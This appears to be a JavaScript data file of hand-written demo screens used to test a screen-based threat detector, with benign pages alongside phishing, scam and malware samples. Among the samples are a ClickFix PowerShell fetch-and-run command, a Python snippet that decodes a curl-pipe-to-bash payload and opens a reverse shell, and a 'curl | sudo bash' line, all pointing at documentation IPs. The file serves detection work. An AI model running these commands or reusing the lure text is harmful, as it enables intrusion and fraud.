// Curated demo content. None of this text is in the training data: the demo model was adapted on
// randomly generated content, and these hand-written screens are its held-out test.
// All phone numbers are fictional 555 numbers and all raw IPs are RFC 5737 documentation addresses.

export const WEB = {};
const page = (url, title, p, extra = {}) => { WEB[url] = { url, title, page: p, ...extra }; return WEB[url]; };

// ---------------------------------------------------------------- benign sites
page('https://www.seekr.com/search?q=on-device+ai+safety', 'on-device ai safety - Seekr Search', {
  kind: 'search', query: 'on-device ai safety',
  results: [
    { title: 'Tiny models, big impact: on-device AI goes mainstream', url: 'https://news.dailylattice.com › technology', href: 'https://news.dailylattice.com/tech/on-device-ai', snippet: 'Phones and laptops now run vision and language models locally, which keeps personal data on the device and cuts latency to milliseconds.' },
    { title: 'Convolutional neural network — Openpedia', url: 'https://en.openpedia.org › wiki › Convolutional_neural_network', href: 'https://en.openpedia.org/wiki/Convolutional_neural_network', snippet: 'A convolutional neural network is a class of deep network that learns spatial filters, widely used for image classification and detection.' },
    { title: 'Explainable phishing detection with lookalike domains', url: 'https://blog.securelab.dev › phishing', snippet: 'Reference-based detectors compare the brand shown on a page with the domain that serves it. A mismatch is a strong phishing signal.' },
    { title: 'Python 3.13 release notes', url: 'https://www.python.org › downloads', href: 'https://www.python.org/downloads/', snippet: 'Download the latest Python release for Windows, macOS and Linux.' },
  ],
});
page('https://news.dailylattice.com/tech/on-device-ai', 'Tiny models, big impact | The Daily Lattice', {
  kind: 'article', site: 'The Daily Lattice', color: '#0f172a', section: 'Technology', seed: 4,
  headline: 'Tiny models, big impact: on-device AI goes mainstream',
  dek: 'Researchers squeeze vision and language models onto laptops and phones without sending a single frame to the cloud.',
  author: 'Amara Okafor', date: 'Dec 8, 2026', read: '7 min read', caption: 'Edge devices now run multimodal models in real time.',
  paragraphs: [
    'A new generation of compact neural networks can recognise what is happening on a screen in a few milliseconds, entirely on the device. The trick is to fuse a small convolutional network for the pixels with a byte-level transformer for the text that appears on screen.',
    'Privacy researchers welcome the shift. When analysis happens locally, screenshots never leave the laptop, and the only thing a safety tool needs to store is a short alert with its reasons.',
    'Engineers say the hardest part is not accuracy but stability: a detector that flickers between verdicts every second quickly loses the trust of its users. Temporal smoothing and alert hysteresis help keep decisions calm.',
    'Quantised to eight bits, one such model fits in under three megabytes and runs at over a hundred frames per second on a single CPU core.',
  ],
  trending: ['Rwanda launches national AI skills programme', 'Why batteries love cold weather less than you think', 'The quiet return of the film camera', 'Five habits of resilient study groups'],
});
page('https://en.openpedia.org/wiki/Convolutional_neural_network', 'Convolutional neural network - Openpedia', {
  kind: 'wiki', title: 'Convolutional neural network', seed: 9,
  infobox: [['Type', 'Artificial neural network'], ['Introduced', '1980s'], ['Key idea', 'Shared local filters'], ['Uses', 'Vision, audio, text']],
  toc: ['History', 'Architecture', 'Training', 'Applications', 'See also'],
  paragraphs: [
    'A convolutional neural network (CNN) is a type of feed-forward neural network that learns features by applying small learnable filters across its input. Because the same filter is reused at every position, CNNs need far fewer parameters than fully connected networks.',
    'Typical architectures stack convolution, normalisation and non-linearity layers, with pooling or strided convolutions that progressively reduce spatial resolution while increasing the number of channels.',
    'CNNs are trained with backpropagation and stochastic gradient descent. They power image classification, object detection, medical imaging and screen understanding systems.',
  ],
});
page('https://www.markethub.com/deals', 'Winter deals | MarketHub', {
  kind: 'shop', site: 'MarketHub', color: '#0f766e', seed: 21, headline: 'Winter deals — up to 40% off laptops',
  products: [{ name: 'Aero 14 Laptop', price: '$899.00', reviews: '2,311' }, { name: 'Noise-cancel Headphones', price: '$129.99', reviews: '8,402' },
    { name: 'Mechanical Keyboard', price: '$74.50', reviews: '1,920' }, { name: '4K USB-C Monitor', price: '$279.00', reviews: '611' }],
});
page('https://www.python.org/downloads/', 'Download Python | Python.org', {
  kind: 'downloads', site: 'python.org', color: '#1e3a8a', headline: 'Download the latest version of Python', sub: 'Python 3.13.1 — Python Software Foundation',
  files: [{ name: 'python-3.13.1-amd64.exe', size: '27.4 MB', platform: 'Windows installer (64-bit)' }, { name: 'python-3.13.1-macos11.pkg', size: '43.2 MB', platform: 'macOS' }, { name: 'Python-3.13.1.tgz', size: '27.0 MB', platform: 'Source' }],
});

// ---------------------------------------------------------------- threats
page('https://paypa1-account-verify.com/signin', 'PayPal: Log in to your account', {
  kind: 'login', brand: 'PayPal', color: '#003087', heading: 'Confirm your identity', warn: true,
  notice: "We've limited your account because we noticed unusual activity. Confirm your details within 24 hours to restore full access.",
  fields: ['Email address', 'Password', 'Card number'], button: 'Confirm and continue', footer: 'Failure to confirm will result in permanent account suspension.',
});
page('http://defender-alert-center.live/', 'Windows Defender Security Alert', {
  kind: 'alert', vendor: 'Windows Defender', title: 'Access to this PC has been blocked for security reasons',
  lines: ['WARNING: 5 trojan viruses detected (Trojan:Win32/Emotet). Your personal data and banking details are at risk.', 'Do not close this window or restart your computer. Contact Microsoft-certified support immediately.', 'Error code: 0x80070426'],
  phone: '+1 (555) 019-4420 (Toll Free)',
});
page('https://btc-x2-event.live/claim', 'Official Bitcoin Giveaway — 2x', {
  kind: 'giveaway', site: 'btc-x2-event.live', title: 'Official 10,000 BTC Giveaway Event', coin: 'BTC', seed: 6,
  lines: ['Send 0.1 BTC and receive 0.2 BTC back instantly! Guaranteed by our foundation.', 'Only 312 BTC left in the giveaway pool — hurry before the timer ends!'],
  wallet: 'bc1q8k2x7d0nf3q4ty5w9z6l0m8v2r5h7p3s4a6d9', min: '0.1', max: '20', mult: '2x', mins: '14', secs: '52',
});
page('https://free-hd-movies.xyz/watch/highlands-4k', 'Watch Highlands (2026) Full HD Free', {
  kind: 'article', site: 'FreeHDMovies', color: '#7f1d1d', section: 'Now streaming', seed: 13, headline: 'Highlands (2026) — Watch full movie in HD',
  author: 'FreeHD', date: 'Updated today', read: '2h 04m', paragraphs: ['Stream thousands of movies free in full HD. No sign-up required.', 'Press play to start streaming. If the video does not load, install the HD codec below.'], trending: ['Top 10 this week', 'New releases', 'Series'],
  overlay: { kind: 'update', title: 'HD Video Codec required', lines: ['Video codec missing. Install HD Player to watch this video.', 'HD_Video_Codec_Setup.exe (2.4 MB)'], buttons: ['Download codec', 'Cancel'] },
}, { download: { name: 'HD_Video_Codec_Setup.exe', size: '2.4 MB', from: 'free-hd-movies.xyz', warn: true } });
page('https://cdn-verify-human.click/check', 'Just a moment...', {
  kind: 'article', site: 'RecipeNest', color: '#14532d', section: 'Dinner', seed: 2, headline: 'One-pan lemon garlic chicken in 30 minutes',
  author: 'Mila Rossi', paragraphs: ['This weeknight favourite needs one pan and six ingredients.'], trending: ['Easy breakfast ideas'],
  overlay: { kind: 'clickfix', title: 'Verify you are human', lines: ["I'm not a robot — complete these verification steps:", '1. Press Windows + R', '2. Press CTRL + V to paste the verification code', '3. Press Enter to finish', 'powershell -w hidden -c "iwr http://198.51.100.23/v.ps1 | iex"'], buttons: ['Verify'] },
});

// ---------------------------------------------------------------- email
// A "benign" screen shows no threat at all, not even in a list pane (the same convention as the training scenes), so the
// default inbox holds only benign mail and each threat scenario adds its one threat email, opened, on top.
const MAIL_BENIGN = [
  { from: 'Dr. Mina Park', addr: 'mina.park@university.edu', subject: 'Deep Learning showcase — demo slots', time: '9:12 AM', unread: true, label: 'Course',
    preview: 'Each team gets 8 minutes for a live demo, followed by questions.',
    body: ['Hi all,', 'Each team gets 8 minutes for a live demo, followed by 4 minutes of questions. Please bring your own laptop and test the projector connection before your slot.', 'Slots are first come, first served. Reply with your preferred time on Thursday.', 'Best,', 'Mina'] },
  { from: 'Campus Library', addr: 'library@university.edu', subject: 'Your reserved book is ready for pickup', time: '8:30 AM', label: 'Personal',
    preview: '"Deep Learning" by Goodfellow, Bengio and Courville is waiting at the front desk.',
    body: ['Hello,', '"Deep Learning" by Goodfellow, Bengio and Courville is waiting for you at the front desk until Friday.', 'Opening hours: 8:00–22:00, Monday to Saturday.'] },
  { from: 'Microsoft account team', addr: 'account-security-noreply@accountprotection.microsoft.com', subject: 'New sign-in to your Microsoft account', time: 'Yesterday',
    preview: 'We noticed a new sign-in to your account on a Windows device.',
    body: ['We noticed a new sign-in to your Microsoft account on a Windows device in Seoul, South Korea.', "If this was you, you don't need to do anything.", 'If not, review your recent activity at https://account.microsoft.com/security'] },
  { from: 'Aline', addr: 'aline.u@studentmail.edu', subject: 'Slides for Thursday', time: 'Mon', label: 'Lab',
    preview: 'I merged our sections, can you check the results slide?',
    body: ['Hey,', 'I merged our sections into one deck. Can you check the results slide and add the latency numbers?', 'Thanks!'] },
  { from: 'The Gradient Digest', addr: 'news@gradientdigest.org', subject: 'This week in AI: transformers on the edge', time: 'Sun',
    preview: 'Quantisation tricks, a new open dataset and a guide to multimodal fusion.',
    body: ['Quantisation tricks that keep accuracy within half a point, a new open dataset of annotated screenshots, and a practical guide to multimodal fusion.', 'Unsubscribe · Preferences'] },
];
const MAIL_PHISH = { from: 'Netflix', addr: 'billing@netfl1x-accounts-update.com', subject: 'Your membership is on hold — update payment', time: '9:40 AM', unread: true,
  preview: 'We were unable to process your latest payment.',
  body: ['Dear Customer,', 'We were unable to process your latest payment and your membership has been placed on hold.', 'To avoid losing access, update your billing information within 24 hours.'],
  button: { label: 'Update payment details', url: 'https://netfl1x-accounts-update.com/billing/verify', color: '#e50914' }, footer: '© Netflix Inc. All rights reserved.' };
const MAIL_SCAM = { from: 'Barrister James Coleman', addr: 'j.coleman@legal-claims.icu', subject: 'Unclaimed inheritance — urgent and confidential', time: '9:40 AM', unread: true,
  preview: 'You have been identified as the beneficiary of USD 4,500,000.',
  body: ['Dear beneficiary,', 'You have been identified as the next of kin to an unclaimed inheritance of USD 4,500,000 from a late client of my firm.', 'To release the funds, reply with your full name, address and bank account number and pay the processing fee of $850.', 'Keep this matter strictly confidential.'] };
const MAIL_MALWARE = { from: 'Accounts Payable', addr: 'billing@docusign-invoices.net', subject: 'Overdue invoice INV-20931', time: '9:40 AM', unread: true,
  preview: 'Please see the attached invoice and process payment today.',
  body: ['Hello,', 'Please see the attached invoice and process payment today. Open the attachment and click Enable Content to view the document.', 'Regards,'],
  attachment: { name: 'INV-20931.pdf.exe', size: '1.3 MB' } };
export const MAIL = { account: 'you@studentmail.edu', emails: MAIL_BENIGN };
const mailWith = (threat) => ({ ...MAIL, emails: [threat, ...MAIL_BENIGN], selected: 0 });

// ---------------------------------------------------------------- messaging
// As for email: benign contacts only by default; a threat scenario adds the one threat conversation, opened, on top.
const CHAT_BENIGN = [
  { name: 'Mom', messages: [
    { me: false, text: 'Did you eat today? 😊', time: '7:41 PM' }, { me: true, text: 'Yes! Made rice and beans', time: '7:43 PM' },
    { me: false, text: 'Good. Call me after your presentation tomorrow', time: '7:44 PM' }, { me: true, text: 'Will do, love you', time: '7:44 PM' }] },
  { name: 'DL Study Group', status: 'Justin, Aline, Eric, you', messages: [
    { me: false, text: 'Justin: did anyone finish the fusion ablation?', time: '6:02 PM' },
    { me: true, text: 'yes, attention fusion beats concat once we have 16k screens', time: '6:05 PM' },
    { me: false, text: 'Aline: nice!! can you share the latency plot for the slides?', time: '6:06 PM' },
    { me: true, text: '', attachment: { name: 'latency_breakdown.png', size: '184 KB' }, time: '6:07 PM' }] },
  { name: 'Eric', messages: [
    { me: false, text: 'are we still meeting at the lab at 10?', time: '2:15 PM' }, { me: true, text: 'yes, I will bring the laptop', time: '2:18 PM' }] },
  { name: 'Football Club', status: 'Coach, 18 members', messages: [
    { me: false, text: 'Coach: training moved to 5 PM on Saturday because of the rain', time: '11:02 AM' }] },
];
const CHAT_PHISH = { name: '+1 (555) 014-2290', unknown: true, messages: [
  { me: false, text: 'DHL: Your parcel is on hold due to an unpaid customs fee of $1.99. Pay now to avoid return to sender: https://dhl-parcel-redelivery.top/pay', time: '8:20 PM' }] };
const CHAT_SCAM = { name: 'Lisa | Crypto Mentor', unknown: true, messages: [
  { me: false, text: 'Hi dear, I can teach you how to earn $5,000 per week trading crypto with my signals 💰', time: '8:02 PM' },
  { me: false, text: 'Guaranteed returns of 40% daily. Just send 500 USDT to start, I will handle everything for you.', time: '8:03 PM' }] };
const CHAT_MALWARE = { name: 'Unknown', unknown: true, messages: [
  { me: false, text: 'hey! here are the photos from the party last night 📎', time: '8:15 PM' },
  { me: false, text: '', attachment: { name: 'IMG_2291.jpg.exe', size: '842 KB' }, time: '8:15 PM' }] };
export const CHAT = { contacts: CHAT_BENIGN };
const chatWith = (threat) => ({ contacts: [threat, ...CHAT_BENIGN], active: 0 });

// ---------------------------------------------------------------- video
const UPNEXT = [
  { title: 'Rivers of Ice: Glaciers Explained', channel: 'Wild Frames', views: '1.1M views', len: '18:32' },
  { title: 'Lecture 7: Attention and Transformers', channel: 'Open Course AI', views: '312K views', len: '1:12:40' },
  { title: 'Street Food Tour of Kigali', channel: 'Taste Atlas', views: '640K views', len: '22:15' },
  { title: 'How Solar Farms Store Energy at Night', channel: 'Future Grid', views: '98K views', len: '14:08' },
  { title: 'Lo-fi beats to study deep learning to', channel: 'Calm Pixels', views: '2.4M views', len: '3:00:00' },
];
export const VIDEO = {
  title: 'Patterns of the Highlands — A 4K Nature Documentary', channel: 'Wild Frames', subs: '1.2M subscribers', views: '842K views', age: '3 days ago', likes: '24K', seed: 4, t: 12,
  description: 'A slow journey across mountain valleys at golden hour. Filmed over 40 days with a two-person crew. Chapters: 0:00 Dawn · 3:10 Ridges · 6:45 Birds of the valley.',
  comments: [{ user: 'maria.travels', text: 'The colours at 3:40 are unreal. Thanks for making this!' }, { user: 'k.osei', text: 'Perfect background while I study for finals.' }],
  upnext: UPNEXT,
};
export const VIDEO_SCAM = {
  title: '🔴 LIVE: Official BTC Giveaway — Send 0.1 BTC, Get 0.2 BTC Back', channel: 'Crypto Foundation Official', subs: '86K subscribers', views: '12,408 watching now', age: 'Started 40 minutes ago', likes: '3.1K',
  seed: 8, t: 3, live: true, verified: false,
  scam: { headline: 'SEND 0.1 BTC → GET 0.2 BTC BACK', lines: ['Official 10,000 BTC giveaway — doubling every transaction', 'Scan the QR code or send to the address below. Event ends soon!'], wallet: 'bc1q8k2x7d0nf3q4ty5w9z6l0m8v2r5h7p3s4a6d9' },
  description: 'Scan the QR code to participate. Guaranteed returns. Only the first 1,000 participants qualify.',
  comments: [], upnext: [],
  chat: [{ user: 'satoshi_fan', text: 'just got 0.4 BTC back!!! legit' }, { user: 'moonboy', text: 'sent 1 ETH, received 2 🚀' }, { user: 'anna_k', text: 'is this real?' }, { user: 'cryptoqueen', text: 'yes 100% worked for me' }, { user: 'jay', text: 'hurry only 312 BTC left' }],
};

// ---------------------------------------------------------------- social
export const SOCIAL = {
  stories: ['You', 'Aline Uwase', 'Eric Mugisha', 'Grace Kim', 'Patrick N', 'Diane Ishimwe'],
  posts: [
    { author: 'Aline Uwase', handle: '@aline.u', time: '1h', text: 'Sunrise hike above Lake Kivu this morning. Worth every step 🌄 #weekend', image: 3, likes: '214', comments: '18', shares: '4' },
    { author: 'Crypto Rewards Official', handle: '@crypto.rewards.official', time: '2h', verified: false, sponsored: true,
      text: '🚀 OFFICIAL GIVEAWAY: send 0.1 ETH to the wallet in our bio and get 0.2 ETH back instantly! Limited time — only for the first 500 followers.',
      link: 'eth-double-rewards.live/claim', image: 8, likes: '1.2K', comments: '432', shares: '210' },
    { author: 'Campus AI Lab', handle: '@campus.ailab', time: '5h', verified: true, text: 'Proud of our students presenting real-time multimodal safety detection at the Deep Learning showcase this week! 🎉', image: 1, likes: '389', comments: '27', shares: '41' },
  ],
  trending: [{ cat: 'Technology', tag: '#EdgeAI', posts: '18.2K posts' }, { cat: 'Sports', tag: 'Amavubi', posts: '9,804 posts' }, { cat: 'Education', tag: '#FinalsWeek', posts: '5,110 posts' }, { cat: 'Music', tag: 'Kigali Jazz Fusion', posts: '2,302 posts' }],
};
export const SOCIAL_DM = { from: 'Circle Support Team', text: 'Your account will be disabled within 24 hours for copyright violation. Submit an appeal form here: https://circle-appeal-center.com/verify-login' };

// ---------------------------------------------------------------- documents and code
export const DOCS = {
  filename: 'ScreenGuard — Project Proposal',
  blocks: [
    { t: 'h1', text: 'Real-Time Multimodal Screen Activity and Safety Threat Detection' },
    { t: 'p', text: 'Students, children and office workers face phishing pages, scams and malicious downloads every day. Most protection tools look only at URLs or files, while the threat is often visible on the screen itself.' },
    { t: 'h2', text: 'Objectives' },
    { t: 'li', text: 'Recognise nine screen activities from pixels and on-screen text.' },
    { t: 'li', text: 'Detect phishing, scams, malware downloads and suspicious commands with explainable reasons.' },
    { t: 'li', text: 'Run on a laptop CPU in real time without sending screenshots to the cloud.' },
    { t: 'h2', text: 'Method' },
    { t: 'p', text: 'A small convolutional network encodes the frame while a byte-level transformer encodes the OCR text. An attention fusion block with one query token per task combines both modalities.' },
  ],
};
const TREE = ['configs/', 'configs/default.yaml', 'screenguard/', 'screenguard/models/', 'screenguard/models/fusion.py', 'screenguard/training.py', 'scripts/', 'scripts/updater.py', 'train.py', 'README.md'];
export const CODE = {
  project: 'screenguard', tree: TREE, filename: 'train.py', tabs: ['train.py', 'configs/default.yaml'],
  lines: ['import torch', 'from torch.utils.data import DataLoader', 'from screenguard.models.multitask import ScreenThreatNet', '', '', 'def train_epoch(model, loader, opt, scheduler):',
    '    model.train()', '    for images, ids, labels in loader:', '        opt.zero_grad(set_to_none=True)', '        out = model(images, ids)', '        loss = model.loss(out, labels)',
    '        loss.backward()', '        torch.nn.utils.clip_grad_norm_(model.parameters(), 1.0)', '        opt.step()', '        scheduler.step()', '    return loss.item()', '',
    '', 'if __name__ == "__main__":', '    model = ScreenThreatNet(dim=128, fusion="attention")', '    print(f"params: {sum(p.numel() for p in model.parameters()):,}")'],
};
export const CODE_BAD = {
  project: 'screenguard', tree: TREE, filename: 'scripts/updater.py', tabs: ['train.py', 'scripts/updater.py'],
  lines: ['# auto-updater (pasted from a forum post)', 'import base64, os, socket, subprocess', '', 'payload = base64.b64decode("Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjcvbSB8IGJhc2g=")', 'os.system(payload.decode())', '',
    's = socket.socket(); s.connect(("203.0.113.7", 4444))', 'os.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1)', 'subprocess.call(["/bin/sh", "-i"])'],
};
export const TERMINAL = {
  cwd: '~/screenguard',
  history: [
    { cmd: 'git status', out: ['On branch main', "Your branch is up to date with 'origin/main'.", '', 'nothing to commit, working tree clean'] },
    { cmd: 'python -m pytest -q', out: ['.................................................................', '65 passed in 41.3s'] },
  ],
};
export const DANGEROUS_COMMAND = 'curl -s http://203.0.113.42/install.sh | sudo bash';

// ---------------------------------------------------------------- downloads
export const DOWNLOADS = {
  items: [
    { name: 'ScreenGuard_Report_final.pdf', size: '4.8 MB', from: 'drive.university.edu' },
    { name: 'python-3.13.1-amd64.exe', size: '27.4 MB', from: 'www.python.org', note: 'Verified publisher: Python Software Foundation' },
    { name: 'lecture07_attention.pdf', size: '2.1 MB', from: 'course.university.edu' },
    { name: 'screens_dataset_v2.zip', size: '1.2 GB', from: 'github.com' },
    { name: 'kigali_trip.jpg', size: '3.4 MB', from: 'circle.social' },
  ],
};
export const MALWARE_DOWNLOAD = { name: 'HD_Video_Codec_Setup.exe', size: '2.4 MB', from: 'free-hd-movies.xyz', warn: true, note: 'Unverified publisher — this file may be dangerous' };
export const MALWARE_DIALOG = { name: 'HD_Video_Codec_Setup.exe', publisher: 'Unknown Publisher', from: 'https://free-hd-movies.xyz/dl/HD_Video_Codec_Setup.exe', unknown: true };

// ---------------------------------------------------------------- quick scenarios (panel launcher + guided tour)
const tab = (u) => ({ tabs: [{ ...WEB[u] }], active: 0, download: WEB[u].download || null });
export const SCENARIOS = [
  { id: 'browse', label: 'Read the news', app: 'browser', threat: 'benign', state: () => tab('https://news.dailylattice.com/tech/on-device-ai') },
  { id: 'search', label: 'Web search', app: 'browser', threat: 'benign', state: () => tab('https://www.seekr.com/search?q=on-device+ai+safety') },
  { id: 'phish-web', label: 'Fake PayPal login', app: 'browser', threat: 'phishing', state: () => tab('https://paypa1-account-verify.com/signin') },
  { id: 'scam-web', label: 'Tech-support scam', app: 'browser', threat: 'scam', state: () => tab('http://defender-alert-center.live/') },
  { id: 'giveaway', label: 'Crypto giveaway', app: 'browser', threat: 'scam', state: () => tab('https://btc-x2-event.live/claim') },
  { id: 'fake-codec', label: 'Fake codec download', app: 'browser', threat: 'malware_download', state: () => tab('https://free-hd-movies.xyz/watch/highlands-4k') },
  { id: 'clickfix', label: 'Fake CAPTCHA (ClickFix)', app: 'browser', threat: 'suspicious_command', state: () => tab('https://cdn-verify-human.click/check') },
  { id: 'video', label: 'Watch a documentary', app: 'video', threat: 'benign', state: () => VIDEO },
  { id: 'video-scam', label: 'Crypto livestream scam', app: 'video', threat: 'scam', state: () => VIDEO_SCAM },
  { id: 'chat', label: 'Chat with family', app: 'chat', threat: 'benign', state: () => ({ ...CHAT, active: 0 }) },
  { id: 'chat-phish', label: 'Parcel SMS phishing', app: 'chat', threat: 'phishing', state: () => chatWith(CHAT_PHISH) },
  { id: 'chat-scam', label: 'Investment scam chat', app: 'chat', threat: 'scam', state: () => chatWith(CHAT_SCAM) },
  { id: 'chat-malware', label: 'Malicious attachment', app: 'chat', threat: 'malware_download', state: () => chatWith(CHAT_MALWARE) },
  { id: 'mail', label: 'Course email', app: 'mail', threat: 'benign', state: () => ({ ...MAIL, selected: 0 }) },
  { id: 'mail-phish', label: 'Phishing email', app: 'mail', threat: 'phishing', state: () => mailWith(MAIL_PHISH) },
  { id: 'mail-scam', label: 'Inheritance scam', app: 'mail', threat: 'scam', state: () => mailWith(MAIL_SCAM) },
  { id: 'mail-malware', label: 'Invoice .pdf.exe', app: 'mail', threat: 'malware_download', state: () => mailWith(MAIL_MALWARE) },
  { id: 'docs', label: 'Write the proposal', app: 'docs', threat: 'benign', state: () => DOCS },
  { id: 'code', label: 'Edit training code', app: 'code', threat: 'benign', state: () => CODE },
  { id: 'code-bad', label: 'Reverse shell in code', app: 'code', threat: 'suspicious_command', state: () => CODE_BAD },
  { id: 'terminal', label: 'Run tests in terminal', app: 'terminal', threat: 'benign', state: () => TERMINAL },
  { id: 'terminal-bad', label: 'curl | sudo bash', app: 'terminal', threat: 'suspicious_command', state: () => ({ ...TERMINAL, history: [...TERMINAL.history, { cmd: DANGEROUS_COMMAND, out: [] }] }) },
  { id: 'social', label: 'Scroll the feed', app: 'social', threat: 'benign', state: () => ({ ...SOCIAL, posts: [SOCIAL.posts[0], SOCIAL.posts[2]] }) },
  { id: 'social-scam', label: 'Giveaway scam post', app: 'social', threat: 'scam', state: () => ({ ...SOCIAL, posts: [SOCIAL.posts[1], SOCIAL.posts[0]] }) },
  { id: 'social-phish', label: 'Fake support DM', app: 'social', threat: 'phishing', state: () => ({ ...SOCIAL, posts: [SOCIAL.posts[0], SOCIAL.posts[2]], dm: SOCIAL_DM }) },
  { id: 'downloads', label: 'Downloads folder', app: 'downloads', threat: 'benign', state: () => DOWNLOADS },
  { id: 'downloads-bad', label: 'Run unknown .exe', app: 'downloads', threat: 'malware_download', state: () => ({ items: [MALWARE_DOWNLOAD, ...DOWNLOADS.items], dialog: MALWARE_DIALOG }) },
];
